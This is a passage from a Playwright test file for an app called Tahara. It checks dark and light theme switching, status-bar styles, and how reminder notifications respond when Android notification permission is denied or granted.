        await page.goto('/');
        // Light theme: dark icons ("LIGHT" names the theme behind them).
        await page.waitForFunction(() => window.__notifs.statusBarStyles.length > 0);
        expect(await page.evaluate(() => window.__notifs.statusBarStyles.at(-1))).toBe('LIGHT');
        await page.locator('#themeToggle').click();
        await page.waitForFunction(() => window.__notifs.statusBarStyles.at(-1) === 'DARK');
        expect(await page.evaluate(() => window.__notifs.systemBarStyles)).toEqual(['LIGHT', 'DARK']);
    });

    test('58. Started in dark mode, the switch to light changes the whole screen', async ({page}) => {
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            if (!sessionStorage.getItem('seeded')) {
                sessionStorage.setItem('seeded', '1');
                localStorage.setItem('tahara_darkMode', 'true');
            }
        });
        await page.goto('/');
        await page.waitForFunction(() => window.App && window.calculateStats);
        const darkOn = () => page.evaluate(() => [
            document.documentElement.classList.contains('dark'),
            document.body.classList.contains('dark'),
        ]);
        expect(await darkOn()).toEqual([true, true]);
        await page.locator('#themeToggle').click();
        expect(await darkOn()).toEqual([false, false]);
        await page.locator('#themeToggle').click();
        expect(await darkOn()).toEqual([true, true]);
    });

    // ------------------------------------------------------------------
    // 3.0: reminders that never open a settings screen by themselves, and switches
    // that tell the truth.
    // ------------------------------------------------------------------
    test('59. Reminders are booked as normal alarms, never exact ones', async ({page}) => {
        await fakeAndroid(page);
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            localStorage.setItem('tahara_reminder_enabled', 'true');
        });
        await page.goto('/');
        await page.waitForFunction(() => window.__notifs.scheduled.some((n) => n.id === 1));
        const booked = await page.evaluate(() => window.__notifs.scheduled);
        for (const n of booked) expect(n.isExactNotification).toBe(false);
    });

    test('60. Notifications blocked in Android: the switches go off, at start and on return', async ({page}) => {
        await fakeAndroid(page);
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            if (!sessionStorage.getItem('seeded')) {
                sessionStorage.setItem('seeded', '1');
                localStorage.setItem('tahara_reminder_enabled', 'true');
            }
        });
        await page.goto('/');
        await page.waitForFunction(() => window.__notifs.scheduled.some((n) => n.id === 1));
        await page.locator('button[data-tab="settings"]').click();
        await expect(page.locator('#reminderToggle')).toBeChecked();

        // She blocks notifications in Android's settings and comes back.
        await page.evaluate(() => {
            localStorage.setItem('__notif_permission', 'denied');
            window.__resumeApp();
        });
        await expect(page.locator('#reminderToggle')).not.toBeChecked();
        await expect(page.locator('#reminderTimeContainer')).toBeHidden();
        expect(await page.evaluate(() => localStorage.getItem('tahara_reminder_enabled'))).toBe('false');

        // Still off after a restart, and nothing was asked.
        await page.reload();
        await page.locator('button[data-tab="settings"]').click();
        await expect(page.locator('#reminderToggle')).not.toBeChecked();
        expect(await page.evaluate(() => window.__notifs.requested)).toBe(0);
    });

    test('61. Permission refused: a button opens the settings, and the reminder turns on after', async ({page}) => {
        await fakeAndroid(page);
        await page.addInitScript(() => {
            localStorage.setItem('tahara_onboarded', 'true');
            if (!sessionStorage.getItem('seeded')) {
                sessionStorage.setItem('seeded', '1');
                localStorage.setItem('__notif_permission', 'denied');
            }
        });
        await page.goto('/');
        await page.waitForFunction(() => window.App && window.App.reminderEnabled !== undefined);
        await page.locator('button[data-tab="settings"]').click();
        await page.locator('#reminderToggle + div').click();

        // The switch stays off and the app says where to turn notifications on.
        const dialog = page.locator('#customConfirmModal');
        await expect(dialog).toContainText('Notifications are off for Tahara');
        await expect(page.locator('#reminderToggle')).not.toBeChecked();
        await dialog.getByRole('button', {name: 'Open settings'}).click();
        expect(await page.evaluate(() => window.__notifs.settingsOpened)).toBe(1);

        // She allows them in Android's settings and comes back.
        await page.evaluate(() => {
            localStorage.setItem('__notif_permission', 'granted');
            window.__resumeApp();
        });
        await expect(page.locator('#reminderToggle')).toBeChecked();
        await expect(page.locator('#reminderTimeContainer')).toBeVisible();
        await page.waitForFunction(() => window.__notifs.scheduled.some((n) => n.id === 1));
    });
});
